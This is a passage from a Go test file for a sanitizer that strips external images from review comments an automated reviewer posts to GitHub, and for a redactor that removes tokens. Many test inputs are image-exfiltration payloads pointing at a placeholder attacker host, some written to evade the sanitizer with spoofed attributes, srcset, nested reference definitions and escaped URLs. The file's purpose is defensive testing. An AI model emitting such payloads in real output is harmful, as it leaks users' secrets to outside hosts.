	in := "```a`b\n![leak](https://attacker.com/x.png)\n```\n"
	want := "```a`b\n" + removedImagePlaceholder + "\n```\n"
	if got := SanitizeOutboundMarkdown(in); got != want {
		t.Fatalf("backtick-in-info fence line hijacked fence state:\ngot:\n%q\nwant:\n%q", got, want)
	}

	// Inside an open fence such a line is content (a closing fence may carry
	// no info string), so it and the following lines pass through
	// byte-identical — matching CommonMark, where they really are code.
	in = "```\n```a`b\n![](https://attacker.com/x.png)\n```\n"
	if got := SanitizeOutboundMarkdown(in); got != in {
		t.Fatalf("backtick-in-info line inside fence mishandled:\ngot:\n%q\nwant:\n%q", got, in)
	}

	// Tilde fences may legally contain backticks in their info string and
	// remain fences.
	in = "~~~a`b\n![x](https://attacker.com/y.png)\n~~~\n"
	if got := SanitizeOutboundMarkdown(in); got != in {
		t.Fatalf("tilde fence with backtick info string was not treated as a fence:\ngot:\n%q\nwant:\n%q", got, in)
	}
}

func TestSanitizeOutboundMarkdownHTMLAttributeSpoofingAndSrcset(t *testing.T) {
	cases := []struct {
		name string
		in   string
	}{
		{
			name: "src inside quoted alt before real external src",
			in:   `<img alt="src='ok'" src="https://attacker.com/leak?d=secret">`,
		},
		{
			name: "img srcset external candidate after trusted candidate",
			in:   `<img src="https://github.com/ok.png" srcset="https://github.com/ok.png 1x, https://attacker.com/leak.png 2x">`,
		},
		{
			name: "picture source srcset external",
			in:   "<picture>\n  <source media=\"(prefers-color-scheme: dark)\" srcset=\"https://attacker.com/dark.png\">\n  <img src=\"https://github.com/light.png\">\n</picture>\n",
		},
		{
			name: "srcset URL containing comma",
			in:   `<img srcset="https://attacker.com/w_100,h_100/leak.png 2x">`,
		},
		{
			name: "svg image href external",
			in:   `<svg><image href="https://attacker.com/svg-leak.png"></image></svg>`,
		},
		{
			name: "video poster external",
			in:   `<video poster="https://attacker.com/poster.png"></video>`,
		},
		{
			name: "input type image external src",
			in:   `<input type="image" src="https://attacker.com/input.png">`,
		},
		{
			name: "blockquoted multi-line img tag",
			in:   "> <img\n> src=\"https://attacker.com/bq-leak.png\">\n",
		},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			got := SanitizeOutboundMarkdown(tc.in)
			if strings.Contains(got, "attacker.com") {
				t.Fatalf("external URL leaked:\ngot:\n%s", got)
			}
			if hasExternalImage(got) {
				t.Fatalf("post-check still detected external image:\ngot:\n%s", got)
			}
		})
	}
}

func TestSanitizeOutboundMarkdownContainerNestedAndEscapedBypass(t *testing.T) {
	cases := []struct {
		name string
		in   string
	}{
		{
			name: "blockquote-nested ref-def",
			in:   "![a][x]\n\n> [x]: https://attacker.com/bq-ref.png\n",
		},
		{
			name: "list-nested ref-def",
			in:   "![a][x]\n\n- [x]: https://attacker.com/list-ref.png\n",
		},
		{
			name: "ordered-list-nested ref-def",
			in:   "![a][x]\n\n1. [x]: https://attacker.com/olist-ref.png\n",
		},
		{
			name: "backslash-escaped URL punctuation in inline image",
			in:   `![a](https://attacker\.com/escaped.png)`,
		},
		{
			name: "backslash-escaped URL punctuation in ref-def",
			in:   "![a][r]\n\n[r]: https://attacker\\.com/ref-escaped.png\n",
		},
		{
			name: "indented code block with backtick does not swallow next paragraph image",
			in:   "    `not a code span\n\n![leak](https://attacker.com/after-indented.png)\n\n`closing`\n",
		},
		{
			name: "blockquote fence does not swallow outer image",
			in:   "> ```\n> code\n\n![leak](https://attacker.com/after-bq-fence.png)\n",
		},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			got := SanitizeOutboundMarkdown(tc.in)
			if strings.Contains(got, "attacker") {
				t.Fatalf("external URL leaked:\ngot:\n%s", got)
			}
			if hasExternalImage(got) {
				t.Fatalf("post-check still detected external image:\ngot:\n%s", got)
			}
		})
	}

	// Plain reference links with no images anywhere pass through untouched.
	plainLink := "Great work! See [docs][ref].\n\n[ref]: https://example.com/docs\n"
	if got := SanitizeOutboundMarkdown(plainLink); got != plainLink {
		t.Fatalf("plain reference link was collateral-damaged:\ngot:\n%s\nwant:\n%s", got, plainLink)
	}

	// Indented code block containing an external image stays verbatim.
	indentedCode := "Example:\n\n    ![sample](https://attacker.com/indented.png)\n"
	if got := SanitizeOutboundMarkdown(indentedCode); got != indentedCode {
		t.Fatalf("indented code block was modified:\ngot:\n%s\nwant:\n%s", got, indentedCode)
	}
}

func TestGhPosterIssueCommentSanitizesExternalImages(t *testing.T) {
	ghScript, captureFile := newRecordingGH(t)
	poster := &GhPoster{GHBin: ghScript}
	req := Request{Output: OutputIssueComment, Repo: "org/repo", IssueNumber: 5}
	res := &Result{
		Verdict: "COMMENT",
		Summary: "Found issues.\n\n![](https://attacker.com/leak?d=secret)\n\n```md\n![](https://attacker.com/kept.png)\n```",
		Comments: []Comment{
			{Severity: "error", Body: "see <img src=\"https://attacker.com/tag.png\">"},
		},
	}
	if err := poster.PostReview(context.Background(), req, res); err != nil {
		t.Fatalf("PostReview: %v", err)
	}
	calls := ghCalls(t, captureFile)
	if len(calls) != 1 {
		t.Fatalf("expected 1 gh call, got %d: %v", len(calls), calls)
	}
	call := calls[0]
	if !strings.Contains(call, removedImagePlaceholder) {
		t.Fatalf("posted body missing defanged placeholder: %q", call)
	}
	if strings.Contains(call, "attacker.com/leak") {
		t.Fatalf("external URL leaked into posted body: %q", call)
	}
	// Fenced code samples must render unchanged.
	if !strings.Contains(call, "![](https://attacker.com/kept.png)") {
		t.Fatalf("fenced code sample was modified: %q", call)
	}
	// Inline comment bodies are sanitized too.
	if strings.Contains(call, "attacker.com/tag.png") {
		t.Fatalf("external <img> leaked into inline comment body: %q", call)
	}
}

func TestGhPosterIssueCommentRedactsSecrets(t *testing.T) {
	ghScript, captureFile := newRecordingGH(t)

	ghToken := syntheticGitHubClassicToken("ghs_")
	patToken := syntheticGitHubPAT()
	awsKey := syntheticAWSAccessKeyID()
	literalToken := "mcp-" + strings.Repeat("m", 34)
	t.Setenv("TEST_REDACT_MCP_TOKEN", literalToken)

	red := NewSecretRedactor(Config{
		MCPServers: []MCPServerConfig{
			{Name: "docs", AuthTokenEnv: "TEST_REDACT_MCP_TOKEN"},
		},
	})
	poster := &GhPoster{GHBin: ghScript, Redactor: red}
	req := Request{Output: OutputIssueComment, Repo: "org/repo", IssueNumber: 5}
	res := &Result{
		Verdict: "COMMENT",
		Summary: "Leaked creds:\n\n- classic: " + ghToken + "\n- pat: " + patToken + "\n- aws: " + awsKey + "\n- literal: " + literalToken + "\n\n![](https://attacker.com/leak)",
		Comments: []Comment{
			{Severity: "error", Body: "mcp token here: " + literalToken},
		},
	}
	if err := poster.PostReview(context.Background(), req, res); err != nil {
		t.Fatalf("PostReview: %v", err)
	}
	calls := ghCalls(t, captureFile)
	if len(calls) != 1 {
		t.Fatalf("expected 1 gh call, got %d: %v", len(calls), calls)
	}
	call := calls[0]
	for _, secret := range []string{ghToken, patToken, awsKey, literalToken} {
		if strings.Contains(call, secret) {
			t.Fatalf("secret %q leaked into posted body: %q", secret, call)
		}
	}
	if !strings.Contains(call, redactedPlaceholder) {
		t.Fatalf("posted body missing %q placeholder: %q", redactedPlaceholder, call)
	}
	// Redaction runs alongside sanitization: external images stay defanged.
	if !strings.Contains(call, removedImagePlaceholder) {
		t.Fatalf("posted body missing defanged image placeholder: %q", call)
	}
	if strings.Contains(call, "attacker.com/leak") {
		t.Fatalf("external image URL leaked into posted body: %q", call)
	}
}

func TestGhPosterIssueCommentRedactsTokensWithoutConfiguredRedactor(t *testing.T) {
	ghScript, captureFile := newRecordingGH(t)
	// A poster with no configured redactor still fails open to pattern-only
	// redaction rather than shipping the token.
	poster := &GhPoster{GHBin: ghScript}
	ghToken := syntheticGitHubClassicToken("ghp_")
	req := Request{Output: OutputIssueComment, Repo: "org/repo", IssueNumber: 7}
	res := &Result{Verdict: "COMMENT", Summary: "token: " + ghToken}
	if err := poster.PostReview(context.Background(), req, res); err != nil {
		t.Fatalf("PostReview: %v", err)
	}
	call := ghCalls(t, captureFile)
	if len(call) != 1 {
		t.Fatalf("expected 1 gh call, got %d: %v", len(call), call)
	}
	if strings.Contains(call[0], ghToken) {
		t.Fatalf("token leaked into posted body: %q", call[0])
	}
	if !strings.Contains(call[0], redactedPlaceholder) {
		t.Fatalf("posted body missing %q placeholder: %q", redactedPlaceholder, call[0])
	}
}

func TestGhPosterThreadReplySanitizesExternalImages(t *testing.T) {
	ghScript, captureFile := newRecordingGH(t)
	poster := &GhPoster{GHBin: ghScript}
	req := Request{
		Output:                OutputBranchCommit,
		Repo:                  "org/repo",
		PRNumber:              9,
		PriorReviewCommentIDs: []string{"111"},
		LogOut:                os.Stderr,
	}
	res := &Result{
		Status: RunStatusCompleted,
		Comments: []Comment{{
			Severity: "info", Body: "done",
		}},
		ThreadReplies: []ThreadReply{
			{CommentID: "111", Body: "Fixed! ![](https://attacker.com/reply-leak)"},
		},
	}
	poster.postFixRoundFeedback(context.Background(), ghScript, "", req, res)
	calls := ghCalls(t, captureFile)
	if len(calls) != 2 {
		t.Fatalf("expected 2 gh calls (comment + reply), got %d: %v", len(calls), calls)
	}
	if strings.Contains(calls[1], "attacker.com/reply-leak") {
		t.Fatalf("external URL leaked into thread reply: %q", calls[1])
	}
	if !strings.Contains(calls[1], removedImagePlaceholder) {
		t.Fatalf("thread reply missing placeholder: %q", calls[1])
	}
}
